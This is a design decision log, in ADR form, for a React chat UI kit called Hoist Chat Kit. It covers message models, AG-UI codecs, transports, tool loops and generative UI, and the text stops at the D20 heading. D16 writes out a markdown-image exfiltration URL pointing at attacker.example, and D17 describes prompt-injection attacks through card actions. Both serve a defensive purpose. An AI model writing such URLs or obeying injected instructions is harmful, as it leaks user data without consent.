# Design Decisions

This log records the significant design choices in Hoist Chat Kit and the reasons for them. It
follows the Architecture Decision Record (ADR) pattern: numbered entries, each with the decision,
the reasons, and the alternatives we rejected. Add new entries at the end.

Each entry opens with a status:

- **Accepted** - in force as written.
- **Amended by Dn** - in force, with the changes that Dn records.
- **Superseded by Dn** - replaced. Dn holds the rule in force.
- **Superseded in part by Dn** - in force, except where Dn replaces it.
- **Withdrawn by Dn** - no longer in force.

When a new entry amends, supersedes or withdraws an older one, update the older entry's status and
its row in the index below, in the same change.

To find what applies to an area, search this file by topic. Read the matching entries that are
still in force, with their amendments. Do not read the whole file.

## Index

| # | Decision | Status |
|---|---|---|
| [D1](#d1-a-standalone-package-that-follows-hoists-own-conventions) | A standalone package that follows Hoist's own conventions | Accepted |
| [D2](#d2-the-kit-owns-its-message-model-and-protocols-plug-in-as-adapters) | The kit owns its message model, and protocols plug in as adapters | Accepted |
| [D3](#d3-messages-are-immutable-records-replaced-on-change) | Messages are immutable records, replaced on change | Accepted |
| [D4](#d4-ag-ui-10-events-are-the-wire-vocabulary) | AG-UI 1.0 events are the wire vocabulary | Superseded in part by D84 |
| [D5](#d5-codecs-translate-wire-formats-transports-carry-them) | Codecs translate wire formats, transports carry them | Accepted |
| [D6](#d6-ndjson-through-xhfetchndjson-is-the-default-transport) | NDJSON through `XH.fetchNdjson` is the default transport | Accepted |
| [D7](#d7-the-client-runs-the-tool-loop) | The client runs the tool loop | Accepted |
| [D8](#d8-generative-ui-goes-through-data-parts-and-a-renderer-registry) | Generative UI goes through data parts and a renderer registry | Amended by D122 and D123 |
| [D9](#d9-desktop-components-first-platform-neutral-models) | Desktop components first, platform-neutral models | Accepted |
| [D10](#d10-css-class-and-variable-names-use-the-xh-chat-prefix) | CSS class and variable names use the `xh-chat` prefix | Accepted |
| [D11](#d11-codeql-runs-only-when-the-repo-is-public) | CodeQL runs only when the repo is public | Accepted |
| [D12](#d12-the-build-check-packs-the-package) | The build check packs the package | Accepted |
| [D13](#d13-finish-reasons-use-the-vercel-ai-sdk-vocabulary) | Finish reasons use the Vercel AI SDK vocabulary | Accepted |
| [D14](#d14-streams-abort-through-fetchoptssignal-not-autoabortkey) | Streams abort through `fetchOpts.signal`, not `autoAbortKey` | Accepted |
| [D15](#d15-generative-ui-is-a-hoist-component-catalog-with-protocols-as-translators) | Generative UI is a Hoist component catalog, with protocols as translators | Amended by D122 |
| [D16](#d16-markdown-images-do-not-load-by-default) | Markdown images do not load by default | Accepted |
| [D17](#d17-a-card-action-shows-exactly-what-it-sends) | A card action shows exactly what it sends | Amended by D56 |
| [D18](#d18-generative-ui-names-carry-the-chatui-prefix) | Generative UI names carry the `ChatUi` prefix | Accepted |
| [D19](#d19-two-conversation-shapes-both-first-class) | Two conversation shapes, both first-class | Amended by D85 |
| [D20](#d20-a-thread-layer-in-the-kit) | A thread layer in the kit | Accepted |
| [D21](#d21-a-workspace-shell) | A workspace shell | Accepted |
| [D22](#d22-generative-ui-binds-data-by-reference-through-four-delivery-modes) | Generative UI binds data by reference, through four delivery modes | Amended by D121 and D148 |
| [D23](#d23-an-activity-timeline-and-one-tool-display-setting) | An activity timeline, and one tool display setting | Amended by D92 |
| [D24](#d24-bring-your-own-llm) | Bring your own LLM | Accepted |
| [D25](#d25-the-hoist-core-streaming-companion-belongs-to-hoist-core) | The hoist-core streaming companion belongs to hoist-core | Accepted |
| [D26](#d26-snapshots-now-a-beta-tag-when-the-v10-api-settles) | Snapshots now, a beta tag when the v1.0 API settles | Superseded |
| [D27](#d27-the-hoist-floor-is-8900) | The Hoist floor is 89.0.0 | Accepted |
| [D28](#d28-no-python-reference-agent-in-v10) | No Python reference agent in v1.0 | Accepted |
| [D29](#d29-ag-ui-interrupts-first-for-server-side-human-in-the-loop) | AG-UI interrupts first for server-side human-in-the-loop | Amended by D86 |
| [D30](#d30-backend-tool-errors-travel-in-the-results-metadata) | Backend tool errors travel in the result's metadata | Accepted |
| [D31](#d31-an-error-boundary-around-each-message-and-each-part) | An error boundary around each message and each part | Accepted |
| [D32](#d32-the-catalog-refuses-schema-keywords-it-cannot-check) | The catalog refuses schema keywords it cannot check | Accepted |
| [D33](#d33-file-chips-follow-the-markdown-image-policy) | File chips follow the markdown image policy | Accepted |
| [D34](#d34-a-silent-stream-fails-as-a-turn-error-coded-stalled) | A silent stream fails as a turn error, coded `stalled` | Amended by D64 |
| [D35](#d35-a-send-blocker-returns-the-reason-to-wait) | A send blocker returns the reason to wait | Accepted |
| [D36](#d36-inline-calls-show-nothing-until-approved) | Inline calls show nothing until approved | Accepted |
| [D37](#d37-a-turn-aborts-with-a-chataborterror-that-names-its-reason) | A turn aborts with a `ChatAbortError` that names its reason | Accepted |
| [D38](#d38-only-a-stop-cancels-and-only-a-step-in-flight) | Only a stop cancels, and only a step in flight | Accepted |
| [D39](#d39-a-new-threads-id-may-change-once-on-its-first-run) | A new thread's id may change once, on its first run | Amended by D55 |
| [D40](#d40-anthropiccodec-is-a-client-mode-codec) | `AnthropicCodec` is a client-mode codec | Accepted |
| [D41](#d41-the-text-transform-sees-the-raw-text) | The text transform sees the raw text | Accepted |
| [D42](#d42-small-additions-to-the-server-mode-spec) | Small additions to the server-mode spec | Accepted |
| [D43](#d43-the-thread-layer-reaches-a-chat-through-three-seams) | The thread layer reaches a chat through three seams | Accepted |
| [D44](#d44-a-run-that-finishes-with-nothing-fails-coded-empty-response) | A run that finishes with nothing fails, coded `empty-response` | Amended by D64 |
| [D45](#d45-the-thread-list-is-a-computed-overlay) | The thread list is a computed overlay | Accepted |
| [D46](#d46-small-additions-to-the-thread-layer-spec) | Small additions to the thread layer spec | Accepted |
| [D47](#d47-choices-in-the-generative-ui-core) | Choices in the generative UI core | Amended by D121, D137, D147 |
| [D48](#d48-only-the-latest-reply-with-changes-can-be-undone) | Only the latest reply with changes can be undone | Superseded by D92 |
| [D49](#d49-choices-in-the-helper-agent-core-seams-and-chatcompletionscodec) | Choices in the helper agent core seams and `ChatCompletionsCodec` | Superseded in part by D52 |
| [D50](#d50-chatservice-reads-chatconfig-and-its-prompt-is-static-text) | `ChatService` reads `chatConfig`, and its prompt is static text | Withdrawn by D81 |
| [D51](#d51-choices-in-the-tool-groups) | Choices in the tool groups | Withdrawn by D80 |
| [D52](#d52-a-codec-sends-one-run_finished-per-step) | A codec sends one `RUN_FINISHED` per step | Accepted |
| [D53](#d53-preview-replaces-approvalpreview) | `preview` replaces `approvalPreview` | Superseded |
| [D54](#d54-choices-in-the-generative-ui-wiring-of-chatmodel) | Choices in the generative UI wiring of `ChatModel` | Accepted |
| [D55](#d55-fixes-from-review-5-of-server-mode) | Fixes from review 5 of server mode | Accepted |
| [D56](#d56-fixes-from-review-5-of-generative-ui) | Fixes from review 5 of generative UI | Amended by D147 and D148 |
| [D57](#d57-the-kit-is-usable-in-layers) | The kit is usable in layers | Accepted |
| [D58](#d58-design-tokens-replace-the-kits-theme-variables) | Design tokens replace the kit's theme variables | Amended by D136 |
| [D59](#d59-kit-wide-settings-live-in-chatkitdefaults) | Kit-wide settings live in `ChatKit.defaults` | Accepted |
| [D60](#d60-reduced-motion-with-reducedmotionspinner) | Reduced motion, with `reducedMotionSpinner` | Accepted |
| [D61](#d61-the-assistant-icon-and-assistant-profiles) | The assistant icon and assistant profiles | Accepted |
| [D62](#d62-a-display-status-over-the-existing-statuses) | A display status over the existing statuses | Accepted |
| [D63](#d63-stalled-is-a-soft-state-before-d34s-hard-timeout) | Stalled is a soft state before D34's hard timeout | Accepted |
| [D64](#d64-a-failure-shows-inline-and-the-next-action-sits-above-the-composer) | A failure shows inline, and the next action sits above the composer | Amended by D120 |
| [D65](#d65-one-announcer-for-the-chat) | One announcer for the chat | Amended |
| [D66](#d66-the-keyboard-map-configurable) | The keyboard map, configurable | Accepted |
| [D67](#d67-drafts-persist-in-local-storage) | Drafts persist in local storage | Accepted |
| [D68](#d68-the-side-panel-is-a-request-seam-with-no-viewer-in-the-kit) | The side panel is a request seam, with no viewer in the kit | Amended by D95 |
| [D69](#d69-a-result-table-renders-a-preview-inline-and-the-grid-in-the-side-panel) | A result table renders a preview inline and the Grid in the side panel | Amended by D156 |
| [D70](#d70-feedback-reasons-and-the-inline-form) | Feedback reasons and the inline form | Accepted |
| [D71](#d71-suggestions-fill-the-composer) | Suggestions fill the composer | Accepted |
| [D72](#d72-source-kinds-favicons-and-fixed-no-answer-replies) | Source kinds, favicons and fixed no-answer replies | Accepted |
| [D73](#d73-helpers-extend-tool-groups) | Helpers extend tool groups | Withdrawn by D80 |
| [D74](#d74-thread-list-additions) | Thread list additions | Amended by D91 |
| [D75](#d75-small-api-additions-the-specs-need) | Small API additions the specs need | Accepted |
| [D76](#d76-the-design-reconciliation-is-adopted-with-the-owner-to-confirm) | The design reconciliation is adopted, with the owner to confirm | Accepted |
| [D77](#d77-feedback-settings-for-strict-backends-and-allow-for-approvals) | Feedback settings for strict backends, and Allow for approvals | Accepted |
| [D78](#d78-choices-in-the-activity-timeline) | Choices in the activity timeline | Amended by D92 |
| [D79](#d79-choices-in-the-component-helper) | Choices in the component helper | Withdrawn by D80 |
| [D80](#d80-component-helpers-leave-the-kit-for-v1) | Component helpers leave the kit for v1 | Accepted |
| [D81](#d81-chatservice-leaves-the-kit) | `ChatService` leaves the kit | Accepted |
| [D82](#d82-a-narrow-interface-needs-a-second-implementer) | A narrow interface needs a second implementer | Accepted |
| [D83](#d83-edit-and-regenerate-can-be-turned-off) | Edit and Regenerate can be turned off | Superseded by D108 |
| [D84](#d84-build-on-the-official-ag-ui-packages-at-the-protocol-layer) | Build on the official AG-UI packages at the protocol layer | Accepted |
| [D85](#d85-ag-ui-requests-carry-the-whole-history-the-chat-holds) | AG-UI requests carry the whole history the chat holds | Accepted |
| [D86](#d86-interrupts-use-standard-ag-ui-only) | Interrupts use standard AG-UI only | Accepted |
| [D87](#d87-choices-in-the-ag-ui-protocol-layer) | Choices in the AG-UI protocol layer | Accepted |
| [D88](#d88-choices-in-ag-ui-interrupts) | Choices in AG-UI interrupts | Accepted |
| [D89](#d89-the-kit-is-built-from-swappable-subsystems) | The kit is built from swappable subsystems | Accepted |
| [D90](#d90-the-chat-ui-layer-is-cut-back-to-its-consumers) | The chat UI layer is cut back to its consumers | Amended by D144 |
| [D91](#d91-choices-made-in-building-d90) | Choices made in building D90 | Accepted |
| [D92](#d92-the-showcase-features-what-stays) | The showcase features: what stays | Accepted |
| [D93](#d93-lessons-from-the-first-real-server-mode-integration) | Lessons from the first real server-mode integration | Accepted |
| [D94](#d94-one-column-width-with-no-separate-cap-on-prose) | One column width, with no separate cap on prose | Accepted |
| [D95](#d95-the-side-panel-has-no-back) | The side panel has no Back | Accepted |
| [D96](#d96-the-thread-layer-reaches-its-conversation-through-chatconversation) | The thread layer reaches its conversation through `ChatConversation` | Accepted |
| [D97](#d97-the-threads-model-is-told-when-its-selection-is-hidden) | The threads model is told when its selection is hidden | Accepted |
| [D98](#d98-a-transcript-names-its-tools-through-gettoolspec) | A transcript names its tools through `getToolSpec` | Accepted |
| [D99](#d99-an-agents-activities-show-in-the-timeline-through-chatactivityspec) | An agent's activities show in the timeline, through `ChatActivitySpec` | Accepted |
| [D100](#d100-the-feedback-controls-stand-alone-over-chatfeedbackhost) | The feedback controls stand alone, over `ChatFeedbackHost` | Accepted |
| [D101](#d101-a-saved-rating-can-lock-through-allowchange) | A saved rating can lock, through `allowChange` | Accepted |
| [D102](#d102-an-app-can-draw-reply-text-through-textrenderer) | An app can draw reply text, through `textRenderer` | Accepted |
| [D103](#d103-a-superseded-attempt-drops-through-metadatasuperseded) | A superseded attempt drops, through `metadata.superseded` | Accepted |
| [D104](#d104-an-unlisted-tools-display-comes-from-gettoolspec-and-never-runs) | An unlisted tool's display comes from `getToolSpec`, and never runs | Accepted |
| [D105](#d105-a-call-that-starts-a-sub-agent-hides-behind-the-sub-agents-row) | A call that starts a sub-agent hides behind the sub-agent's row | Accepted |
| [D106](#d106-the-chat-settles-grows-and-breathes-calmly) | The chat settles, grows and breathes, calmly | Accepted |
| [D107](#d107-stored-ag-ui-events-replay-through-the-live-reducer-by-their-own-clock) | Stored AG-UI events replay through the live reducer, by their own clock | Amended by D115, D120 and D125 |
| [D108](#d108-try-again-can-be-turned-off-too) | Try Again can be turned off too | Accepted |
| [D109](#d109-the-kit-checks-ag-ui-progress-steps-but-does-not-show-them-and-drops-activity-deltas) | The kit checks AG-UI progress steps but does not show them, and drops activity deltas | Accepted |
| [D110](#d110-a-timelines-done-summary-can-leave-out-its-failure-count) | A timeline's done summary can leave out its failure count | Accepted |
| [D111](#d111-a-reply-can-take-no-feedback-by-a-callback) | A reply can take no feedback, by a callback | Accepted |
| [D112](#d112-a-composer-pill-opens-toward-the-room-it-has) | A composer pill opens toward the room it has | Accepted |
| [D113](#d113-the-scope-chip-chooses-any-kind-of-option-and-its-selection-is-literal) | The scope chip chooses any kind of option, and its selection is literal | Accepted |
| [D114](#d114-onsourceclick-takes-a-handler-per-source-type) | `onSourceClick` takes a handler per source type | Accepted |
| [D115](#d115-a-detached-reply-keeps-its-open-work-open) | A detached reply keeps its open work open | Accepted |
| [D116](#d116-the-status-region-holds-only-actions-and-a-turn-running-on-the-server-blocks-sends) | The status region holds only actions, and a turn running on the server blocks sends | Amended by D117 |
| [D117](#d117-the-thread-layer-checks-on-a-turn-running-on-the-server) | The thread layer checks on a turn running on the server | Amended by D118 |
| [D118](#d118-the-thread-layer-checks-on-every-thread-the-list-shows-working) | The thread layer checks on every thread the list shows working | Accepted |
| [D119](#d119-the-thread-layer-asks-the-app-to-title-a-new-thread) | The thread layer asks the app to title a new thread | Accepted |
| [D120](#d120-a-replayed-failure-reads-as-the-same-failure-live) | A replayed failure reads as the same failure live | Accepted |
| [D121](#d121-reply-text-reaches-the-catalog-through-ui-formats) | Reply text reaches the catalog through UI formats | Accepted |
| [D122](#d122-openui-lang-runs-on-thesyss-headless-core-with-the-kits-catalog) | OpenUI Lang runs on Thesys's headless core, with the kit's catalog | Amended by D127, D142 |
| [D123](#d123-adapters-render-partial-documents) | Adapters render partial documents | Amended by D126 |
| [D124](#d124-built-in-generative-ui-components-render-hoist-components) | Built-in generative UI components render Hoist components | Amended by D132 |
| [D125](#d125-the-chat-holds-the-agents-shared-state-and-the-backend-owns-it) | The chat holds the agent's shared state, and the backend owns it | Accepted |
| [D126](#d126-a-document-can-have-state-and-a-component-can-write-a-bound-prop) | A document can have state, and a component can write a bound prop | Accepted |
| [D127](#d127-openui-lang-state-and-queries-run-on-lang-cores-runtime-and-a-program-cannot-change-data) | OpenUI Lang state and queries run on lang-core's runtime, and a program cannot change data | Accepted |
| [D128](#d128-a-spec-gives-a-hoist-component-plain-data-safe-text-and-one-model) | A spec gives a Hoist component plain data, safe text and one model | Amended by D132 |
| [D129](#d129-each-built-in-input-owns-one-hoist-field-and-a-form-sends-within-the-caps-of-a-send) | Each built-in input owns one Hoist field, and a form sends within the caps of a send | Accepted |
| [D132](#d132-a-spec-takes-the-name-of-the-hoist-component-it-renders) | A spec takes the name of the Hoist component it renders | Amended by D140 |
| [D133](#d133-a-tool-opts-in-to-being-allowed-for-the-conversation) | A tool opts in to being allowed for the conversation | Accepted |
| [D134](#d134-the-chat-panel-is-the-drop-zone-for-files) | The chat panel is the drop zone for files | Accepted |
| [D135](#d135-framed-chips-share-one-set-of-variables) | Framed chips share one set of variables | Accepted |
| [D136](#d136-chat-colors-read-hoists-theme-roles) | Chat colors read Hoist's theme roles | Accepted |
| [D137](#d137-an-allow-list-entry-matches-by-origin-and-path-prefix) | An allow list entry matches by origin and path prefix | Accepted |
| [D138](#d138-a-tool-can-refuse-calls-from-ui-actions) | A tool can refuse calls from UI actions | Accepted |
| [D139](#d139-an-answer-renderer-lays-out-a-catalogs-documents) | An answer renderer lays out a catalog's documents | Amended by D155 |
| [D140](#d140-every-built-in-spec-has-the-name-of-its-hoist-component) | Every built-in spec has the name of its Hoist component | Accepted |
| [D141](#d141-the-kit-may-use-hoist-react-preview-apis) | The kit may use hoist-react preview APIs | Accepted. Revisit by Hoist v94 |
| [D142](#d142-an-openui-alias-renames-a-call-and-nothing-more) | An OpenUI alias renames a call, and nothing more | Accepted |
| [D143](#d143-a-component-can-list-the-sources-its-document-cites) | A component can list the sources its document cites | Accepted |
| [D144](#d144-citation-markers-read-ranges) | Citation markers read ranges | Accepted |
| [D145](#d145-a-marker-waits-as-a-placeholder-while-its-reply-streams) | A marker waits as a placeholder while its reply streams | Accepted |
| [D146](#d146-a-component-can-be-kept-from-the-model) | A component can be kept from the model | Accepted |
| [D147](#d147-generative-ui-formats-values-with-hoists-named-formats) | Generative UI formats values with Hoist's named formats | Accepted |
| [D148](#d148-one-rule-plans-every-load-by-reference) | One rule plans every load by reference | Accepted |
| [D149](#d149-an-xy-chart-spec-beside-the-time-series-and-category-charts) | An XY chart spec beside the time series and category charts | Accepted |
| [D150](#d150-the-app-colors-values-by-column-not-the-model) | The app colors values by column, not the model | Accepted |
| [D151](#d151-the-app-sets-the-split-limit) | The app sets the split limit | Accepted |
| [D152](#d152-the-app-resolves-references-once-the-reply-ends) | The app resolves references once the reply ends | Accepted |
| [D153](#d153-charts-pass-hoists-chart-config-through) | Charts pass Hoist's chart config through | Accepted |
| [D155](#d155-an-answers-caption-row-takes-the-apps-items) | An answer's caption row takes the app's items | Accepted. Amends D139 |
| [D156](#d156-every-completed-table-with-rows-expands) | Every completed table with rows expands | Accepted. Amends D69 |
| [D157](#d157-a-send-can-stop-the-reply-in-progress) | A send can stop the reply in progress | Accepted |
| [D158](#d158-stopped-work-merges-in-the-view-not-in-the-messages) | Stopped work merges in the view, not in the messages | Accepted |
| [D159](#d159-an-unsent-message-goes-back-to-the-composer-when-nothing-can-resend-it) | An unsent message goes back to the composer when nothing can resend it | Accepted |

## D1. A standalone package that follows Hoist's own conventions

**Status.** Accepted.

**Decision.** The kit is its own npm package, `@xh/hoist-chat-kit`, with `@xh/hoist` as a peer
dependency. It ships TypeScript and SCSS source, as hoist-react does. Its code follows the Hoist
conventions in full: `HoistModel` for state, `hoistCmp` components with element factories, TC39
decorators, and `xh-` BEM class names.

**Why.** Chat UIs change faster than the rest of Hoist, so the kit needs its own release cycle.
Apps compile it with their own build, together with Hoist, so the kit adds no build step of its
own.

## D2. The kit owns its message model, and protocols plug in as adapters

**Status.** Accepted.

**Decision.** A message is an immutable `ChatMessage` that holds an ordered list of typed parts:
text, reasoning, tool call, file, source and data. Components render this model only. No
component sees a provider's or a protocol's wire format.

**Why.** The agent-to-UI protocols are young and still move. AG-UI reached 1.0 in October 2026,
and A2UI is a release candidate. Our own model keeps that churn out of app code. The part types
and the tool call states follow the Vercel AI SDK `UIMessage` vocabulary, which most chat
libraries share. That keeps each adapter small.

**Alternatives.** Use AG-UI messages or AI SDK messages as the model. Both would tie apps to one
protocol and to its release cycle.

## D3. Messages are immutable records, replaced on change

**Status.** Accepted.

**Decision.** `ChatModel.messages` is an `@observableRef` array of immutable `ChatMessage`
objects. Each streamed change makes a new message and new objects for the changed parts only.

**Why.** This follows the Hoist `StoreRecord` precedent. Memoized components then re-render only
the message and the part that changed. Plain records also serialize for storage with no extra
code.

**Alternatives.** Observable message objects that mutate in place. That is more MobX-native, but
it needs class instances for every part and custom serialization.

## D4. AG-UI 1.0 events are the wire vocabulary

**Status.** Superseded in part by [D84](#d84-build-on-the-official-ag-ui-packages-at-the-protocol-layer).

**Decision.** Transports yield `ChatEvent`s. These are the AG-UI 1.0 events, with the same type
strings and field names. The kit mirrors the types and does not depend on `@ag-ui/*` at runtime.
Kit-specific content travels as AG-UI `CUSTOM` events with the `xh.chat.` name prefix.

**Why.** AG-UI is MIT-licensed, and agent frameworks such as LangGraph, Mastra, Pydantic AI and
Google ADK emit it. Its events map almost one to one onto our parts. Any AG-UI server therefore
works with the kit and needs no adapter. A Hoist server can emit the same events as NDJSON, so we
do not invent a protocol of our own.

**Alternatives.** A kit-native event format. That adds one more protocol for server authors to
learn and gives no interop. A runtime dependency on `@ag-ui/core` pulls in `zod` as a peer for
types we can mirror in one file.

Superseded in part by [D84](#d84-build-on-the-official-ag-ui-packages-at-the-protocol-layer):
the kit depends on `@ag-ui/core` and `@ag-ui/client`. AG-UI stays the wire vocabulary.

## D5. Codecs translate wire formats, transports carry them

**Status.** Accepted.

**Decision.** A `ChatTransport` gets events from a backend. A `ChatCodec` encodes the request
body and decodes the records that come back. `HoistChatTransport` reads NDJSON with
`XH.fetchNdjson`. `SseChatTransport` reads Server-Sent Events (SSE). `AgUiCodec` speaks AG-UI.
`AnthropicCodec` speaks the Anthropic Messages API.

**Why.** Framing (NDJSON or SSE) and format (AG-UI or Anthropic) change independently. With
`AnthropicCodec`, a Hoist server can relay Anthropic's stream line by line and translate nothing.
The translation then lives once, in tested TypeScript, rather than in each app's server.

## D6. NDJSON through `XH.fetchNdjson` is the default transport

**Status.** Accepted.

**Decision.** `HoistChatTransport` posts to a hoist-core endpoint and reads the reply with
`XH.fetchNdjson`. D14 covers how it cancels a stream.

**Why.** It reuses Hoist's auth, correlation IDs, tracing, activity tracking and error decoding.
Hoist apps already have a hoist-core server, and `renderNDJSON` already pairs with
`fetchNdjson`.

**Gap.** `BaseController.renderNDJSON` flushes after the first row, then every 32 KB. Token
streaming needs a flush after each line, so the Toolbox controller writes the stream itself. A
streaming option for hoist-core, with a flush per line and disconnect detection, would remove
that code from every app.

## D7. The client runs the tool loop

**Status.** Accepted.

**Decision.** `ChatModel` runs the agent loop for client tools. When a model call ends with tool
calls that have a client `execute`, the model runs them, sends the results back, and starts the
next call, up to `maxSteps`. Tools the backend runs arrive with their results in the stream, and
the model only displays them.

**Why.** Many chat tools act on the app itself: they change a dashboard or open a view. Only the
browser can run those. The Toolbox weather agent works this way. A server-side agent loop still
works, because the backend then sends both the calls and the results.

## D8. Generative UI goes through data parts and a renderer registry

**Status.** Amended by
[D122](#d122-openui-lang-runs-on-thesyss-headless-core-with-the-kits-catalog):
the kit ships an OpenUI Lang format and adapter, on the catalog. Amended by
[D123](#d123-adapters-render-partial-documents): an adapter gets the reply's streaming state, and
its result renders as partial while the reply streams.

**Decision.** AG-UI `ACTIVITY_SNAPSHOT` events and `xh.chat.data` events become `data` parts. An
app renders them through `ChatModelConfig.dataRenderers`, keyed by `dataType`. A data part with no
renderer shows as JSON. The kit ships no A2UI, OpenUI or MCP Apps renderer in v1.

**Why.** A2UI v1.0 is a release candidate with no official React renderer. OpenUI is
vendor-driven. A correct MCP Apps host needs a sandbox origin and a postMessage bridge, which
need security review. The seam lets each of these plug in later with no change to the core.

**Note.** "Open UI" in the brief is taken to mean Thesys OpenUI, the generative UI framework.
The W3C Open UI group standardizes HTML controls and does not relate to agents.

## D9. Desktop components first, platform-neutral models

**Status.** Accepted.

**Decision.** v1 ships desktop components only, in `desktop/cmp/chat`. `core/`, `transport/` and
`cmp/` do not import from `@xh/hoist/desktop`.

**Why.** The first consumers are desktop dashboards. A mobile package can follow with no change
to the models.

## D10. CSS class and variable names use the `xh-chat` prefix

**Status.** Accepted.

**Decision.** Class names are `xh-chat-*` in BEM form. Theme variables are `--xh-chat-*`, with
defaults built from Hoist variables.

**Why.** The `xh-` prefix marks XH library code. The kit is an XH library, and the `chat`
segment keeps it clear of names that hoist-react may add.

## D11. CodeQL runs only when the repo is public

**Status.** Accepted.

**Decision.** The CodeQL job checks the repo visibility and skips its analysis while the repo is
private.

**Why.** Code scanning on a private repo needs GitHub Code Security, which this repo does not
have. The check turns the scan on by itself when the repo goes public.

## D12. The build check packs the package

**Status.** Accepted.

**Decision.** `pnpm build` packs the package and checks the contents. Every source package must
ship, and specs and planning files must not.

**Why.** The kit ships source, so there is no compile output to build. A missing `files` entry
is the failure a source package is most likely to ship by mistake.

## D13. Finish reasons use the Vercel AI SDK vocabulary

**Status.** Accepted.

**Decision.** A codec maps the provider's stop reason to one of `stop`, `length`, `tool-calls`,
`content-filter` or `other`, and records it as `metadata.finishReason` on the assistant message.
The raw provider value goes in `metadata.stopReason`.
`ChatModel` adds one value of its own, `max-steps`, for a turn that hit its `maxSteps` limit.

**Why.** Apps that show "the reply was cut off" or "the model declined" need one set of values
across providers. The AI SDK set is the one most chat code already knows.

## D14. Streams abort through `fetchOpts.signal`, not `autoAbortKey`

**Status.** Accepted.

**Decision.** `HoistChatTransport` and `SseChatTransport` pass their own `AbortSignal` to the
native fetch through `fetchOpts.signal`. They combine it with the turn's signal through
`AbortSignal.any`.

**Why.** Hoist releases an `autoAbortKey` as soon as the response headers arrive. After that,
`XH.fetchService.abort(key)` returns false and the body keeps streaming, so the server keeps
generating tokens. A signal on the native fetch cancels the body too.

**Cost.** `AbortSignal.any` needs a 2024-or-later browser. That is inside the default Hoist
targets, which hoist-dev-utils sets to the last 2 versions of Chrome, Safari, iOS and Edge. The
signal replaces Hoist's own aborter, so Hoist's `timeout` can reject a request but not abort its
fetch. The transport closes the connection itself in that case. A `signal` option on Hoist's
`FetchOptions`, with abort support for streamed responses, would let the transports drop the
workaround.

**Upstream.** Filed as [xh/hoist-react#4855](https://github.com/xh/hoist-react/issues/4855).

## D15. Generative UI is a Hoist component catalog, with protocols as translators

**Status.** Amended by
[D122](#d122-openui-lang-runs-on-thesyss-headless-core-with-the-kits-catalog):
OpenUI Lang translates into the catalog through a text format and an adapter that the kit ships.

**Decision.** The next deliverable after the chat UI is a generative UI registry. An app
registers Hoist components, such as a grid, a chart or a card, each with a typed props schema.
The kit generates the model's instructions and tools from the catalog, checks each spec the
model writes against it, and renders the result inline in the chat. Protocols such as OpenUI
Lang and A2UI translate into the same catalog specs through an adapter. v1 ships the seam
(`data` parts and `dataRenderers`) and points in this direction. The full registry follows.

**Why.** Hoist had no answer for chat or generative UI, so apps turned to other libraries for both.
The chat UI answers the first half. The second half needs generative UI built on Hoist's own grids
and charts, which are stronger than generic component kits for data-dense apps. A catalog the app
controls keeps the model to known components and known props. XH has a proof of concept that renders
Hoist grids and charts inline in a chat in this way, under tight constraints.

**Update.** The catalog shipped in v1, as designed here: `ChatUiCatalog` in `genui/`, with the
built-in grid, chart, metrics and card in `desktop/cmp/genui/`. Each component is an inline
client tool, so streaming, validation and errors reuse the tool machinery. `ChatUiAdapter` is
the seam for A2UI and OpenUI. The kit ships the interface, and no adapter.

## D16. Markdown images do not load by default

**Status.** Accepted.

**Decision.** `ChatMarkdown` does not load markdown images unless `allowImages` permits them.
A blocked image renders as a link, labeled with its alt text, that the user can choose to open.
An app allows images with `true`, or with a function that decides by source URL. `ChatPanel`
and `ChatMessageList` pass the setting through.

**Why.** An image sends a request to its URL the moment it renders, with no action by the user.
A prompt injection in a web page, a document or a tool result can tell the model to write an
image whose URL holds data from the conversation, such as
`![](https://attacker.example/?d=<secret>)`. The request then sends that data to the attacker's
server. Published attacks on LLM chat products have used this channel. A link needs a click,
so the user sees the URL first.

**Cost.** A model that draws charts or diagrams as markdown images shows links until the app
allows its image host. Apps that show trusted images should allow their own URLs with a
function, not all images with `true`.

**Alternatives.** Strip images entirely, with `disallowedElements`. That hides the alt text,
and the user cannot tell that the reply had an image.

## D17. A card action shows exactly what it sends

**Status.** Amended by [D56](#d56-fixes-from-review-5-of-generative-ui).

**Decision.** The built-in card's follow-up actions send their `prompt` as the user's own
message. The button's tooltip shows the prompt before the click, and the chat shows it as the
user's message after it. A prompt is at most 200 characters.

**Why.** The model writes both the button text and the prompt. The threat is the one in D16: a
prompt injection in a web page, a document or a tool result can steer what the model writes. It
could label a button "Show trades" and make its prompt an instruction the user never meant to give.
One example tells an agent to send data somewhere. A click then sends that instruction with the
user's authority. If the user sees the whole prompt before and after the click, the button cannot
claim one thing and send another unseen. The length cap keeps the whole prompt readable in a
tooltip, and leaves no room to hide a long instruction behind a short one.

**Cost.** A model cannot attach hidden context to an action. It writes the prompt as the user
would say it, and keeps any detail it needs in the conversation.

**Alternatives.** Put the prompt in the composer for the user to send. That adds a step to every
action, and the user still has to read the prompt. Show only the tooltip. A user who does not
hover would not see the prompt before it goes.

Amended by [D56](#d56-fixes-from-review-5-of-generative-ui): a `send` action may carry a small,
visible `context` of record ids.

## D18. Generative UI names carry the `ChatUi` prefix

**Status.** Accepted.

**Decision.** Every public generative UI name starts with `ChatUi` or `chatUi`. Types are
`ChatUiCatalog`, `ChatUiComponentSpec`, `ChatUiGridSpecProps` and `ChatUiGridSpecOptions`.
Components are `ChatUiGrid` and its factory `chatUiGrid`. The functions that return catalog
specs are `chatUiGridSpec()`, `chatUiChartSpec()`, `chatUiMetricsSpec()` and `chatUiCardSpec()`.

**Why.** D10 gives kit names a prefix, so that they never collide with app or Hoist names. A
bare `gridComponent()` or `GridComponentProps` would sit beside an app's own grid code. The
`Spec` suffix says what the function returns, a `ChatUiComponentSpec`, and pairs it with the
component it renders.

**Alternatives.** `chatGridComponent()` and the like. It reads well alone, but adds a third
naming scheme beside `ChatUiGrid` and `ChatUiComponentSpec`, and hides that the result is a spec.

## D19. Two conversation shapes, both first-class

**Status.** Amended by [D85](#d85-ag-ui-requests-carry-the-whole-history-the-chat-holds).

**Decision.** `ChatModel` gains `historyMode: 'client' | 'server'`, default `client`. Client mode
is the first slice's behavior: the browser holds the history and runs the tool loop. In server
mode the request carries only the new messages, a `trigger` (`submit`, `retry`, `regenerate` or
`edit`) and a stable `turnId`. The server's thread, message and run ids replace the browser's.

**Why.** Three enterprise apps reviewed the kit, and all three keep the conversation in a separate
agent service that owns the loop, the tools and the threads. None runs a tool in the browser. The
client shape still serves helper agents on Hoist components, so neither shape replaces the other.
Updates D7.

Amended by [D85](#d85-ag-ui-requests-carry-the-whole-history-the-chat-holds): an AG-UI request
carries every message the chat holds, in both modes.

## D20. A thread layer in the kit

